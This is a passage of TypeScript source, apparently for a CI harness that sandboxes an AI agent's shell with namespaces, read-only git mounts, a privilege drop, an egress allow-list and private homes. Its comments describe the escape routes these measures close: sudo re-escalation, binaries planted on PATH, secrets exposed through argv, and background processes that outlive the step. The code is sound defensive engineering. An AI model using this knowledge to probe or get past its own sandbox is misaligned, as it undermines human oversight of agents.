  const gitDir = resolve(dirname(dotGit), target);
  if (!statOrUndefined(gitDir)?.isDirectory()) {
    throw new Error(
      `${dotGit} points at ${gitDir}, which is not a directory; refusing to start the shell with it unsealed`,
    );
  }
  return gitDir;
}

/**
 * The git directories of the repository the HOST works in: where its `git` (run outside
 * the sandbox, reading that repository's own config) finds `.git/config` and the hooks.
 * `repoDir` is `$GITHUB_WORKSPACE`, which is that repository only when it is checked out
 * at the workspace root; with `actions/checkout` `path:` plus a working directory below it
 * the repository sits below it and `${repoDir}/.git` does not exist, so nothing would be
 * sealed. Found by walking up from the directory the host runs in (no program runs for
 * that, so it works with no root-owned git), plus whatever git itself reports when a
 * root-owned git exists. Throws when a `.git` is found that cannot be followed. Empty when
 * that directory is not in a git repository.
 */
let _hostGitPaths: string[] | undefined;
function hostGitPaths(): string[] {
  if (_hostGitPaths) return _hostGitPaths;
  const cwd = process.cwd();
  const paths = findRepositories(cwd).flatMap((repository) => repository.gitPaths);
  // by absolute path from a root-owned directory: this runs outside the sandbox, so a `git`
  // planted in a writable PATH directory must not be the program that answers. Only an
  // addition to the walk above, never a condition of it.
  const git = trustedBinary("git");
  if (git) {
    try {
      const out = spawnSync(
        git,
        ["rev-parse", "--absolute-git-dir", "--git-common-dir", "--show-toplevel"],
        {
          cwd,
          // no global or system config, no `-c` from the environment, and every directory
          // safe (the checkout may belong to another user)
          env: { ...process.env, ...isolatedGitEnv() },
          stdio: ["ignore", "pipe", "ignore"],
          encoding: "utf-8",
        },
      );
      if (out?.status === 0 && typeof out.stdout === "string") {
        const [gitDir, commonDir, top] = out.stdout.split("\n").filter(Boolean);
        for (const path of [
          gitDir && resolve(cwd, gitDir),
          commonDir && resolve(cwd, commonDir),
          // a worktree or submodule keeps a `.git` FILE here that names the real directory
          top && join(resolve(cwd, top), ".git"),
        ]) {
          if (path) paths.push(path);
        }
      }
    } catch {
      // not a repository: the walk above is the answer
    }
  }
  const unique = [...new Set(paths)];
  if (unique.length > 0) _hostGitPaths = unique;
  return unique;
}

/** locate the repo root once, at the host's first sandboxed command. process.cwd() is
 * unreliable because the host may `process.chdir` into a monorepo subdirectory, and a
 * command's working directory moves the spawn's cwd. we need the actual git working
 * tree root for the .git/* binds. memoized for the lifetime of the host process. Outside GHA it is asked of the root-owned git,
 * else found by walking up for a `.git`; when neither finds one it throws, as a
 * guess at the root would leave the real one unsealed. */
let _repoRoot: string | undefined;
export function resolveRepoRoot(): string {
  if (_repoRoot) return _repoRoot;
  const fromEnv = process.env.GITHUB_WORKSPACE;
  if (fromEnv) {
    _repoRoot = fromEnv;
    return _repoRoot;
  }
  const cwd = process.cwd();
  const git = trustedBinary("git");
  let root: string | undefined;
  if (git) {
    try {
      root = spawnSync(git, ["rev-parse", "--show-toplevel"], {
        cwd,
        env: { ...process.env, ...isolatedGitEnv() },
        stdio: ["ignore", "pipe", "ignore"],
        encoding: "utf-8",
      }).stdout?.trim();
    } catch {
      // fall through to the walk
    }
  }
  root ||= findRepositories(cwd)[0]?.top;
  if (!root) {
    throw new Error(
      `cannot find the git repository root from ${cwd}: no root-owned git answered and no .git was found above it`,
    );
  }
  _repoRoot = root;
  return _repoRoot;
}

/**
 * `setpriv` arguments that turn root inside the namespace into `uid:gid` for good.
 *
 * `--no-new-privs` is the part that matters: with the flag set no exec can gain
 * privileges, so the setuid `sudo` (and `su`, `mount`, `umount`) the runner user
 * normally uses to become root again does nothing, and the mounts above cannot be
 * undone from inside. `--clear-groups` drops the supplementary groups, so the
 * `docker` group's socket is no way out either. `su -p` did neither: the runner
 * user kept passwordless sudo, and every protection here was one `sudo umount` away.
 */
export function dropPrivilegesArgs(uid: number, gid: number): string[] {
  // `--reuid=0` is no drop: the command would keep root and the capabilities to undo every seal
  if (uid === 0)
    throw new Error("the sandbox cannot drop privileges to root: refusing to run as root");
  return [`--reuid=${uid}`, `--regid=${gid}`, "--clear-groups", "--no-new-privs", "--"];
}

type SandboxedMethod = Exclude<SandboxMethod, "none">;

/** the loopback of an offline namespace, which local sockets (a provider's plugin protocol) need. */
const LOOPBACK_UP = "ip link set lo up 2>/dev/null || ifconfig lo up 2>/dev/null;";

/** what a sandboxed spawn needs: the command line, and the env to spawn it with. */
type SandboxInvocation = {
  cmd: string;
  args: string[];
  env: Record<string, string | undefined>;
  /**
   * What goes to the launcher's stdin before anything else: the command's environment, which
   * must not ride in argv (see `envReader`). Absent where the launcher takes it as its own
   * environment (plain `unshare`).
   */
  stdin?: Buffer;
};

/**
 * The argv that runs `params.command` in the sandbox. With `socketPath` the
 * shell also gets its own network namespace (`--net`: no interface but a
 * loopback) and a relay to the egress proxy listening on that unix socket, and
 * its env points the tools at the relay. Without it the shell keeps the host's
 * network (an `open` policy).
 */
function sandboxInvocation(
  method: SandboxedMethod,
  params: {
    command: string;
    env: Record<string, string | undefined>;
    /** the checkout's root: its `.git` and the other sealed paths are mounted read-only. Omit to mount nothing. */
    repoDir?: string | undefined;
    /**
     * the directory the command starts in. With `repoDir` it is entered again after the
     * seal, so a relative path from it reaches the sealed mounts (see `reenterCommand`).
     */
    cwd?: string | undefined;
    timeoutMs?: number | undefined;
    socketPath?: string | undefined;
    /**
     * Start the command in a network namespace with a loopback and nothing else, and no
     * relay: it has no route anywhere. For commands that need no network (see `runSandboxed`).
     */
    offline?: boolean | undefined;
    /**
     * A directory the host made for this command alone. It becomes a tmpfs in the command's
     * namespace and the command's `HOME`, XDG directories and `TMPDIR` are under it, in place of
     * the shell's home (which the agent writes). Mounted before the privilege drop; a launch
     * that cannot mount it does not start.
     */
    privateHome?: string | undefined;
    /** the caller gives the command input on its stdin; without it stdin is empty (`/dev/null`). */
    keepStdin?: boolean | undefined;
  },
): SandboxInvocation {
  const net = params.socketPath !== undefined;
  const offline = !net && params.offline === true;
  // the shell's own home, never the runner's (see home.ts)
  const withHome = {
    ...params.env,
    ...(params.privateHome === undefined ? shellHomeEnv() : privateHomeEnv(params.privateHome)),
  };
  const env = net ? { ...withHome, ...shellProxyEnv() } : withHome;
  const netFlag = net || offline ? ["--net"] : [];

  // Every program is run by absolute path from a root-controlled directory, and the part
  // of the script that runs as root has a PATH of those directories only. The command's
  // own PATH comes back (SANDBOX_PATH) only after the privilege drop, inside the seal, so
  // nothing a sandboxed command plants on its PATH can run with root's privileges, or
  // outside the namespace, however the host's PATH is arranged.
  const bins = launcherPrograms(method === "unshare" ? UNSHARE_PROGRAMS : SUDO_UNSHARE_PROGRAMS);
  if (!bins) {
    throw new Error(
      `the sandbox's programs are not all installed in a root-owned directory (${TRUSTED_PATH})`,
    );
  }
  const root = bins as Record<(typeof SUDO_UNSHARE_PROGRAMS)[number], string>;
  const fsMounts = params.repoDir === undefined ? "" : buildFsMounts(params.repoDir, root);
  const rootPath = `export PATH=${shSingleQuote(TRUSTED_PATH)};`;
  // the mounts above are made over paths the shell may already be standing in: go back
  // in through them, before the privilege drop, or a relative path skips every seal
  const reenter =
    params.repoDir === undefined || params.cwd === undefined
      ? ""
      : reenterCommand(resolve(params.cwd));
  // a command may reach its own egress proxy and no other: the sockets are files, and a
  // file crosses network namespaces. Its own is bound onto a mountpoint outside the sockets'
  // directory and an empty filesystem hides the directory (it exists before any command
  // starts, see `egressSocketDir`). A command with no route gets the cover and no socket.
  // Every launch method shares this `setup`, which runs as root before the privilege drop.
  const proxyCover = net || offline ? proxySocketCover(root, params.socketPath) : "";
  const relaySocket = net ? egressBoundSocketPath() : "";
  // the private home is mounted after the seals (none of them is over it) and made ready by the command's own user
  const homeMount =
    params.privateHome === undefined
      ? ""
      : privateHomeCommands(params.privateHome, root.mount, userInfo());
  const homeInit =
    params.privateHome === undefined
      ? ""
      : `mkdir -p -m 0700 ${privateHomeDirs(params.privateHome).map(shSingleQuote).join(" ")}; `;
  const setup = `${rootPath} ${procCleanup(root)} ${socketCleanup(root)} ${stdinDirCover(root)} ${fsMounts} ${homeMount} ${proxyCover} ${reenter}`;
  // biome-ignore lint/suspicious/noTemplateCurlyInString: we need to restore the PATH variable
  const pathRestore = 'export PATH="${SANDBOX_PATH:-$PATH}"; ';
  const sandboxPath = env.PATH ?? "";
  const { PATH: _commandPath, ...envWithoutPath } = env;

  const label = getSandboxHost().label;
  if (method === "unshare") {
    const netup = net
      ? `${netnsStartupScript({ socketPath: relaySocket, nodePath: process.execPath, label })} `
      : offline
        ? `${LOOPBACK_UP} `
        : "";
    return {
      cmd: root.unshare,
      args: [
        "--pid",
        "--fork",
        "--mount-proc",
        ...netFlag,
        root.bash,
        "-c",
        `${setup} ${netup}${pathRestore}${homeInit}${params.command}`,
      ],
      env: { ...envWithoutPath, PATH: TRUSTED_PATH, SANDBOX_PATH: sandboxPath },
    };
  }

  // The command's environment is not given to root as arguments (`env K=V`): argv shows in
  // /proc/<pid>/cmdline of `sudo`, `env`, `unshare` and `bash` to every process of the same user
  // for as long as the command runs, secrets included. It goes down the launcher's stdin instead
  // and the dropped shell reads and exports it (`envReader`), so root's own environment is its
  // PATH and where the command's PATH comes back from, and a loader or shell-startup variable
  // (`LD_PRELOAD`, `BASH_ENV`...) is set only after the drop, where it reaches the command as it
  // always did and never runs as root.
  // drop back to original user after PROC_CLEANUP / FS_MOUNTS so files aren't
  // owned by root. sudo is only needed for unshare + the mount setup; the
  // actual command should run as the normal user to avoid ownership
  // mismatches with files created by the Node.js parent process.
  const { uid, gid } = userInfo();
  const dropArgs = dropPrivilegesArgs(uid, gid);
  // setpriv leaves the environment alone (unlike `su`, which can reset PATH via
  // ALWAYS_SET_PATH in /etc/login.defs), so the restore below, after the drop, is what
  // gives the command its PATH back.
  // enforce the timeout INSIDE the namespace with coreutils `timeout`. The
  // process group here descends from root-owned `sudo`, so the unprivileged
  // Node parent's killProcessGroup() gets EPERM and can't stop a runaway child
  // — it survives to (and past) the JS ceiling. `timeout` runs as the same
  // unprivileged user as the command, kills reliably, and --kill-after=5
  // escalates to SIGKILL 5s after the initial SIGTERM if the child ignores it.
  // `timeout` and the `bash` it starts are run by absolute path from root-owned directories, like
  // every other program of the launch: this line runs after the PATH restore, so a bare name would
  // be looked up on the command's own PATH, where a planted `timeout` that drops its options
  // would remove the only foreground time bound.
  // Background procs pass no timeoutMs (they run until kill_background).
  const userCommand =
    params.timeoutMs && params.timeoutMs > 0
      ? `${shSingleQuote(root.timeout)} --kill-after=5 --signal=TERM ${Math.ceil(params.timeoutMs / 1000)}s ${shSingleQuote(root.bash)} -c ${shSingleQuote(params.command)}`
      : params.command;
  // the relay runs as the user, not root: root must never exec a binary the
  // sandboxed user could have replaced.
  const netup = net
    ? `${netnsStartupScript({ socketPath: relaySocket, nodePath: process.execPath, dropArgs, label })} `
    : offline
      ? `${LOOPBACK_UP} `
      : "";
  return {
    cmd: root.sudo,
    args: [
      root.env,
      `PATH=${TRUSTED_PATH}`,
      `SANDBOX_PATH=${sandboxPath}`,
      root.unshare,
      "--pid",
      "--fork",
      "--mount-proc",
      ...netFlag,
      root.bash,
      "-c",
      `${setup} ${netup}exec ${shSingleQuote(root.setpriv)} ${dropArgs.join(" ")} ${shSingleQuote(root.bash)} -c ${shSingleQuote(envReader(params.keepStdin === true) + pathRestore + homeInit + userCommand)}`,
    ],
    // nothing rides sudo's own environment: the command's is on stdin
    env: {},
    stdin: environmentStream(envWithoutPath),
  };
}

/** is the shell sandboxed (CI) with its network restricted to the allow-list? */
function shellNetworkRestricted(method: SandboxMethod): method is SandboxedMethod {
  return method !== "none" && shellNetworkPolicy().mode === "allowlist";
}

/** cached: can this runner give the shell its own network namespace and relay? */
let netnsAvailable: boolean | undefined;

/**
 * Probe the real invocation (namespace, loopback, relay start-up, privilege
 * drop) around `true`. One probe per process; any failure, a missing `ip` or
 * `setpriv` included, means "no", and the shell then refuses to run.
 */
function canIsolateNetwork(method: SandboxedMethod): boolean {
  if (netnsAvailable !== undefined) return netnsAvailable;
  // a stand-in for a proxy's socket: the launcher binds it like the real one, so the probe
  // also proves that the runner can make the mounts that keep each command to its own proxy
  const stand = join(egressSocketDir(), "probe.sock");
  writeFileSync(stand, "");
  recordEgressSocket(stand);
  const probe = sandboxInvocation(method, {
    command: "true",
    env: { PATH: process.env.PATH },
    socketPath: stand,
  });
  try {
    const result = probe.stdin
      ? withStdinFile(probe.stdin, (fd) =>
          spawnSync(probe.cmd, probe.args, {
            timeout: 15_000,
            stdio: [fd, "ignore", "ignore"],
            env: probe.env,
          }),
        )
      : spawnSync(probe.cmd, probe.args, { timeout: 15_000, stdio: "ignore", env: probe.env });
    netnsAvailable = result.status === 0;
  } catch {
    netnsAvailable = false;
  }
  rmSync(stand, { force: true });
  log.debug(`shell network namespace ${netnsAvailable ? "available" : "unavailable"}`);
  return netnsAvailable;
}

/**
 * Get the shell's network ready before a spawn: start the egress proxy, or
 * refuse. Outside CI there is no sandbox (see `detectSandboxMethod`), so nothing
 * here applies. In CI a runner that cannot give the shell its own network
 * namespace fails CLOSED, as the missing PID namespace does, unless the policy is
 * `open` (see `configureShellNetwork`).
 */
function prepareShellNetwork(
  offline = false,
  egressHosts?: readonly string[],
): Promise<unknown> | undefined {
  const method = detectSandboxMethod();
  if (method === "none") return undefined;
  if (offline) {
    // no proxy to start: the command gets a namespace with no route at all
    if (!canIsolateNetwork(method)) {
      const message =
        "the sandboxed command was not started: this runner cannot give it its own network namespace " +
        "(it needs `unshare --net`, `ip` and `setpriv`), so it cannot be run without a network.";
      noteShellNetworkUnavailable(message);
      throw new Error(message);
    }
    return undefined;
  }
  if (!shellNetworkRestricted(method)) {
    announceOpenShellNetwork();
    return undefined;
  }
  if (!canIsolateNetwork(method)) {
    const hint = getSandboxHost().networkOptOutHint;
    const message =
      "the sandboxed shell was not started: this runner cannot give it its own network namespace " +
      "(it needs `unshare --net`, `ip` and `setpriv`), so its network access cannot be limited to an allow-list." +
      (hint ? ` ${hint}` : "");
    noteShellNetworkUnavailable(message);
    throw new Error(message);
  }
  // only the first call has anything to wait for; later ones stay synchronous, so a
  // spawn is not pushed a tick later than it always was.
  if (egressHosts !== undefined) {
    return egressSocketPath(egressHosts) === undefined
      ? ensureScopedEgressProxy(egressHosts)
      : undefined;
  }
  return egressSocketPath() === undefined ? ensureEgressProxy() : undefined;
}

function spawnShell(params: SpawnParams): ChildProcess {
  const spawnOpts = {
    env: params.env,
    cwd: params.cwd,
    stdio: params.stdio,
    detached: true,
  };
  const sandboxMethod = detectSandboxMethod();
  const ci = isCiRun();

  if (sandboxMethod === "none" && sandboxRequired()) {
    throw new Error(SANDBOX_REQUIRED_MESSAGE);
  }
  if (ci && sandboxMethod === "none") {
    throw new Error(
      "pid namespace isolation is required in CI but unavailable (both unshare and sudo unshare failed)",
    );
  }

  if (sandboxMethod === "none") {
    return spawn("bash", ["-c", params.command], spawnOpts);
  }

  // resolve the actual git repo root (NOT params.cwd, which the agent may choose,
  // NOT process.cwd(), which the host may have chdir'd into a subdirectory).
  // resolveRepoRoot prefers $GITHUB_WORKSPACE in CI and falls back to `git rev-parse`.
  const repoRoot = resolveRepoRoot();

  let socketPath: string | undefined;
  if (!params.offline && shellNetworkRestricted(sandboxMethod)) {
    socketPath = egressSocketPath(params.egressHosts);
    if (!socketPath) {
      throw new Error(
        "the shell's network proxy is not running; refusing to start it unrestricted",
      );
    }
  }

  const invocation = sandboxInvocation(sandboxMethod, {
    command: params.command,
    env: params.env,
    repoDir: repoRoot,
    cwd: params.cwd,
    timeoutMs: params.timeoutMs,
    socketPath,
    offline: params.offline,
    privateHome: params.privateHome,
    keepStdin: params.input !== undefined,
  });
  const launch = (stdio: StdioOptions) =>
    spawn(invocation.cmd, invocation.args, { ...spawnOpts, stdio, env: invocation.env });
  // The command's environment is not given as an argument (see `envReader`): it is the head of
  // the launcher's stdin, a file made for this launch, with the caller's input behind it.
  const { stdin } = invocation;
  const child = stdin
    ? withStdinFile(params.input ? Buffer.concat([stdin, params.input]) : stdin, (fd) =>
        launch([
          fd,
          ...(Array.isArray(params.stdio) ? params.stdio.slice(1) : [params.stdio, params.stdio]),
        ]),
      )
    : launch(params.stdio);
  trackSandboxChild(child, sandboxMethod);
  return child;
}

/**
 * The process groups of sandboxed children this process started and that have not exited. `sudo
 * kill` runs as root, so it is only ever pointed at one of these: a pid from anywhere else (0, 1,
 * a number that has been reused since) is not the sandbox's to signal.
 */
const sandboxGroups = new Set<number>();

/**
 * Register a sandboxed child with the host's own teardown (`SIGINT`/`SIGTERM`, a crash, a normal
 * exit), which stops tracked children, and remember its group for `sudoKillGroup`. Under `sudo
 * unshare` the group is root-owned and the host cannot signal it, so the signal goes through sudo.
 */
function trackSandboxChild(child: ChildProcess, method: SandboxedMethod): void {
  const pid = child.pid;
  if (!pid) return;
  sandboxGroups.add(pid);
  trackChild({
    child,
    killGroup: true,
    ...(method === "sudo-unshare" ? { signalGroup: (signal) => sudoKillGroup(pid, signal) } : {}),
  });
  child.once("exit", () => {
    sandboxGroups.delete(pid);
    untrackChild(child);
  });
}

/** signal a process group through `sudo`. Background procs spawned under
 * sudo-unshare belong to a root-owned group, so the unprivileged Node parent's
 * process.kill(-pid) gets EPERM; `sudo kill` (already proven available by the
 * sudo-unshare probe) reaches it. A negative pid targets the whole group,
 * matching process.kill(-pid) semantics. Best-effort — swallows failures. */
function sudoKillGroup(pid: number, signal: "SIGTERM" | "SIGKILL"): void {
  // only a group this process started: this runs as root, and `-0`, `-1` and a reused pid reach
  // the whole session or someone else's processes
  if (!Number.isSafeInteger(pid) || pid < 2 || !sandboxGroups.has(pid)) return;
  const flag = signal === "SIGKILL" ? "-KILL" : "-TERM";
  // sudo by its absolute path, and `kill` looked up only in root-owned directories: this
  // spawn runs in the host process, so a `sudo` or `kill` planted on PATH would run
  // there with the run's secrets
  const sudo = trustedBinary("sudo");
  if (!sudo) return;
  try {
    spawnSync(sudo, ["kill", flag, `-${pid}`], {
      timeout: 5000,
      stdio: "ignore",
      env: { PATH: TRUSTED_PATH },
    });
  } catch {
    /* nothing more we can do from here */
  }
}

/**
 * Signal a background process's whole group, whichever way it was sandboxed.
 * Under `sudo unshare` the group is owned by root, so `process.kill(-pid)` gets
 * EPERM and the kill has to go through sudo; elsewhere the plain kill works.
 * "No such process" is the group already being gone and is silent; any other
 * failure is logged, because a process that outlives the step keeps write access
 * to the workspace and $HOME during the workflow's later steps.
 */
export function signalBackgroundGroup(pid: number, signal: "SIGTERM" | "SIGKILL"): void {
  if (getSandboxMethod() === "sudo-unshare") {
    sudoKillGroup(pid, signal);
    return;
  }
  try {
    process.kill(-pid, signal);
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code !== "ESRCH") {
      log.warning(`could not ${signal} background process group ${pid}: ${errorMessage(error)}`);
    }
  }
}

/** SIGTERM a process group, give it 200ms to exit cleanly, then SIGKILL it.
 * `signal` delivers one signal to the group; a throw from it propagates. */
async function termThenKill(signal: (sig: "SIGTERM" | "SIGKILL") => void): Promise<void> {
  signal("SIGTERM");
  await sleep(200);
  signal("SIGKILL");
}

/** kill process and its entire process group */
async function killProcessGroup(proc: ChildProcess): Promise<void> {
  const pid = proc.pid;
  if (!pid) return;
  try {
    await termThenKill((sig) => process.kill(-pid, sig));
  } catch {
    try {
      proc.kill("SIGKILL");
    } catch {
      /* already dead */
    }
  }
}

/** chars of shell output kept inline in the agent reply. anything past this
 * blows the agent's context budget on commands that dump big logs (test
 * runners, build tools, grep on large trees), so the overflow is spilled
 * to a tempfile the agent can re-read selectively (cat/tail/grep). */
export const MAX_OUTPUT_CHARS = 5000;

/** if `output` exceeds `MAX_OUTPUT_CHARS`, persist the captured output (itself
 * bounded by `MAX_CAPTURE_CHARS`) to a tempfile and return the last
 * `MAX_OUTPUT_CHARS` prefixed with a sentinel pointing at the saved path.
 * otherwise return as-is. */
export function capOutput(output: string): string {
  if (output.length <= MAX_OUTPUT_CHARS) return output;
  const fullPath = writeToolOutputFile(
    requireHostTempDir(),
    `shell-${randomUUID().slice(0, 8)}.log`,
    output,
  );
  const elided = output.length - MAX_OUTPUT_CHARS;
  return `... [${elided} chars truncated; output saved to ${fullPath}] ...\n${output.slice(-MAX_OUTPUT_CHARS)}`;
}

/** hard ceiling on the stdout/stderr we hold in memory WHILE a command runs.
 * `capOutput` only spills to a tempfile AFTER exit, so without this the live
 * accumulator grows by string-concat on every `data` event — a child that streams
 * hundreds of MB before exiting (runaway build/test, `cat` of a huge file) can OOM the
 * runner first. Tail-preferring: the newest output, where errors surface, wins —
 * which also matches `capOutput` keeping the tail. Set far above MAX_OUTPUT_CHARS so it
 * never interferes with normal output, only bounds the pathological case. */
export const MAX_CAPTURE_CHARS = 5_000_000;

/** A string accumulator bounded to ~`limit` chars, keeping the TAIL. The trim is
 * amortized (the buffer is allowed to reach 2× before slicing back) so steady-state
 * appends stay O(1). `droppedChars()` reports how much of the head was discarded. */
export function createCappedBuffer(limit: number) {
  let buf = "";
  let dropped = 0;
  const slack = limit * 2;
  const trim = (): void => {
    if (buf.length > limit) {
      const cut = buf.length - limit;
      buf = buf.slice(cut);
      dropped += cut;
    }
  };
  return {
    push(chunk: string): void {
      buf += chunk;
      if (buf.length > slack) trim();
    },
    value(): string {
      trim();
      return buf;
    },
    droppedChars(): number {
      trim();
      return dropped;
    },
  };
}

// detect `git` as a command invocation in any position a shell would start a new
// command: at the start, after a separator (`;`, `&`, `|`, newline, carriage
// return), or inside a subshell / command substitution / brace group (`(`,
// backtick, `$(`, `{`). Tolerates one or more launcher prefixes
// (`sudo`/`env`/`command`/`exec`/`nohup`). Matches `git` only when followed by
// whitespace or end-of-string, so it never fires on `.gitignore`, `digit`,
// `legit`, `git-lfs`, etc.
//
// NOTE: this is a UX redirect to the dedicated git tools, NOT a security
// boundary — in restricted mode the shell runs in a stripped, token-free sandbox
// with `.git` mounted read-only, so a `git` the agent slips past this still has
// no credentials and can't tamper with repo config. The detection is kept broad
// so the redirect isn't trivially defeated, but it is NOT relied on to contain a
// hostile `git` — that is the sandbox's job.
const GIT_INVOCATION =
  /(?:^|\$\(|[\n\r;&|`({])\s*(?:(?:sudo|env|command|exec|nohup)\s+)*git(?:\s|$)/;

/** Does `command` invoke `git` (see `GIT_INVOCATION`)? A host's shell tool may refuse those. */
export function isGitCommand(command: string): boolean {
  return GIT_INVOCATION.test(command.trim());
}

/**
 * The directory a shell command starts in: `requested` when the agent named one, else the
 * host's own working directory. The agent chooses `working_directory`, so it must name a
 * place the shell is meant to work in: the checkout, or the run's temp dir. Anything else
 * (the runner's home, `/etc`, the host's own tree) is refused. Symlinks are resolved
 * first, so a link inside the checkout that points out of it is refused too, and the
 * command starts in the real path.
 */
export function resolveShellWorkingDirectory(requested: string | undefined): string {
  if (requested === undefined) return process.cwd();
  let real: string;
  try {
    real = realpathSync(resolve(requested));
  } catch {
    throw new Error(`working_directory ${requested} does not exist`);
  }
  const allowed = [resolveRepoRoot(), getSandboxHost().tempDir()].flatMap((root) => {
    if (!root) return [];
    try {
      return [realpathSync(root)];
    } catch {
      return [];
    }
  });
  if (!allowed.some((root) => within(real, root))) {
    throw new Error(
      `working_directory ${requested} is outside the repository and the run's temp directory; ` +
        "the shell only works inside them",
    );
  }
  return real;
}

/**
 * Start `command` in the shell's sandbox, on the shell's network, without waiting for it, and
 * say how to find it again: a `bg-` handle, its pid (its process group's), and its files. Its
 * output goes to a new log file in the run's temp dir and its pid to a new pid file beside it
 * (both created exclusively, never over an existing path). It runs until
 * {@link killBackground} ends its process group. Throws when it did not start, and, like
 * `runSandboxed`, when CI offers no sandbox or no network namespace for the allow-list.
 */
export async function startBackground(params: {
  command: string;
  env: Record<string, string | undefined>;
  cwd: string;
}): Promise<{ handle: string; pid: number; outputPath: string; pidPath: string }> {
  const networkReady = prepareShellNetwork();
  if (networkReady) await networkReady;
  const tempDir = requireHostTempDir();
  const handle = `bg-${randomUUID().slice(0, 8)}`;
  const outputPath = join(tempDir, `${handle}.log`);
  const pidPath = join(tempDir, `${handle}.pid`);
  const logFd = openSync(outputPath, "ax", 0o644);
  let proc: ChildProcess;
  try {
    proc = spawnShell({
      command: params.command,
      env: params.env,
      cwd: params.cwd,
      stdio: ["ignore", logFd, logFd],
    });
  } finally {
    closeSync(logFd);
  }
  if (!proc.pid) {
    throw new Error("failed to start background process");
  }
  proc.unref();
  writeFileSync(pidPath, `${proc.pid}\n`, { flag: "wx" });
  return { handle, pid: proc.pid, outputPath, pidPath };
}

/** How long a command's streams must be silent after it ended, while something still holds them open. */
const EXIT_DRAIN_MS = 100;
/** How many such waits at most, for a background process that goes on writing. */
const EXIT_DRAIN_ROUNDS = 20;

/**
 * run one foreground command in the shell's sandbox and collect its
 * bounded output. every caller (a shell tool, lifecycle hooks) gets the same
 * namespace, mounts and timeout enforcement. `exitCode` is 124 on
 * a timeout, 128+signo when a signal ended it (the shell's own convention), and
 * -1 only when the process never started — `spawnError` then says why. throws
 * when CI offers no PID-namespace isolation (see `spawnShell`), or no network
 * namespace to hold the shell to the allow-list (see `prepareShellNetwork`).
 */
export async function runSandboxed(params: {
  command: string;
  env: Record<string, string | undefined>;
  cwd: string;
  timeout: number;
  /** live-stream chunks as they arrive, on top of the buffered `output`.
   * lifecycle hooks use this to keep a long `pnpm test` visible in the
   * workflow log instead of silent until it exits. */
  onStdout?: (chunk: string) => void;
  onStderr?: (chunk: string) => void;
  /**
   * `"shell"` (the default): the network is the shell's, the allow-list the host configured.
   * `"none"`: the command gets a network namespace with no route out at all, for work that
   * needs no network. Refused, like the shell, when the runner cannot give it a namespace.
   */
  network?: "shell" | "none";
  /**
   * With `network: "shell"`: the hostnames this command may reach instead of the shell's
   * allow-list (a narrower list, for code that holds credentials). Ignored when the policy is
   * `open`, which is its own explicit opt-out.
   */
  egressHosts?: readonly string[];
  /** bytes written to the command's stdin, which is then closed; without it stdin is empty. */
  input?: Uint8Array;
  /** the most of each stream kept in memory (the tail); default {@link MAX_CAPTURE_CHARS}. */
  captureLimit?: number;
  /**
   * A directory the caller made for this command alone, to be its home: a tmpfs over it in the
   * command's own namespace, with `HOME`, the XDG directories and `TMPDIR` under it, instead of
   * the shell's home. For a command that holds a credential and must not read what the agent
   * could write into the shell's home (`~/.gitconfig`, `~/.config/<tool>`).
   */
  privateHome?: string;
}): Promise<SandboxedRun> {
  const offline = params.network === "none";
  const networkReady = prepareShellNetwork(offline, params.egressHosts);
  if (networkReady) await networkReady;
  const proc = spawnShell({
    command: params.command,
    env: params.env,
    cwd: params.cwd,
    stdio: [params.input === undefined ? "ignore" : "pipe", "pipe", "pipe"],
    ...(params.input === undefined ? {} : { input: params.input }),
    timeoutMs: params.timeout,
    offline,
    ...(params.egressHosts === undefined ? {} : { egressHosts: params.egressHosts }),
    ...(params.privateHome === undefined ? {} : { privateHome: params.privateHome }),
  });

  if (params.input !== undefined) {
    // a command that exits without reading its input closes the pipe: not a failure of ours
    proc.stdin?.on("error", () => {});
    proc.stdin?.end(params.input);
  }

  // bound the in-memory accumulators so a child that streams more than
  // MAX_CAPTURE_CHARS before exiting can't OOM the runner before capOutput runs.
  const limit = params.captureLimit ?? MAX_CAPTURE_CHARS;
  const stdoutBuf = createCappedBuffer(limit);
  const stderrBuf = createCappedBuffer(limit);
  let timedOut = false,
    exited = false,
    received = 0;
  proc.stdout?.on("data", (chunk: Buffer) => {
    received += chunk.length;
    const text = chunk.toString();
    stdoutBuf.push(text);
    params.onStdout?.(text);
  });
  proc.stderr?.on("data", (chunk: Buffer) => {
    received += chunk.length;
    const text = chunk.toString();
    stderrBuf.push(text);
    params.onStderr?.(text);
  });

  const timeoutId = setTimeout(() => {
    if (exited) return;
    timedOut = true;
    // setTimeout can't await the callback, so observe the kill promise here —
    // a kill failure is logged instead of becoming a silent unhandled rejection.
    // The exit race still resolves the call either way.
    void killProcessGroup(proc).catch((err) => {
      log.warning(`shell timeout: failed to kill process group: ${errorMessage(err)}`);
    });
  }, params.timeout);

  type Ended = { code: number | null; signal: NodeJS.Signals | null; spawnError?: string };
  const ended = await new Promise<Ended>((resolve) => {
    const done = (r: Ended) => {
      exited = true;
      clearTimeout(timeoutId);
      resolve(r);
    };
    // `exit` can be delivered before the last output has been read, above all when the host was
    // busy as the command ended: settling there loses the output. `close` comes once both streams
    // are read to their end. A background process that kept a stream open holds `close` back, so
    // the wait also ends when nothing more arrives.
    proc.on("close", (code, signal) => done({ code, signal }));
    proc.on("exit", (code, signal) => {
      exited = true;
      clearTimeout(timeoutId);
      let seen = received;
      const settleWhenQuiet = (rounds: number) =>
        setTimeout(() => {
          // after a poll for input: a timer that is overdue runs before the streams are read
          setImmediate(() => {
            if (received === seen || rounds <= 1) return done({ code, signal });
            seen = received;
            settleWhenQuiet(rounds - 1);
          });
        }, EXIT_DRAIN_MS);
      settleWhenQuiet(EXIT_DRAIN_ROUNDS);
    });
    // 'error' also fires when a KILL fails — EPERM against the root-owned group
    // under sudo-unshare — and the child is still running then. only an error
    // before a pid existed means it never started; anything later waits for
    // 'exit', which the in-namespace `timeout` still guarantees.
    proc.on("error", (err) => {
      if (proc.pid === undefined) done({ code: null, signal: null, spawnError: errorMessage(err) });
      else log.warning(`shell: ${errorMessage(err)}`);
    });
  });

  const stdout = stdoutBuf.value();
  const stderr = stderrBuf.value();
  let output = stderr ? (stdout ? `${stdout}\n${stderr}` : stderr) : stdout;
  // Note the head we discarded to bound memory. Appended at the END so it
  // survives capOutput's tail-keep and is visible inline.
  const droppedChars = stdoutBuf.droppedChars() + stderrBuf.droppedChars();
  if (droppedChars > 0)
    output = `${output}\n[${droppedChars} chars of earlier output dropped to bound runner memory]`;
  if (timedOut)
    output = output
      ? `${output}\n[timed out after ${params.timeout}ms]`
      : `[timed out after ${params.timeout}ms]`;

  let exitCode = ended.code ?? (timedOut ? 124 : -1);
  if (ended.code === null && !timedOut && ended.signal) {
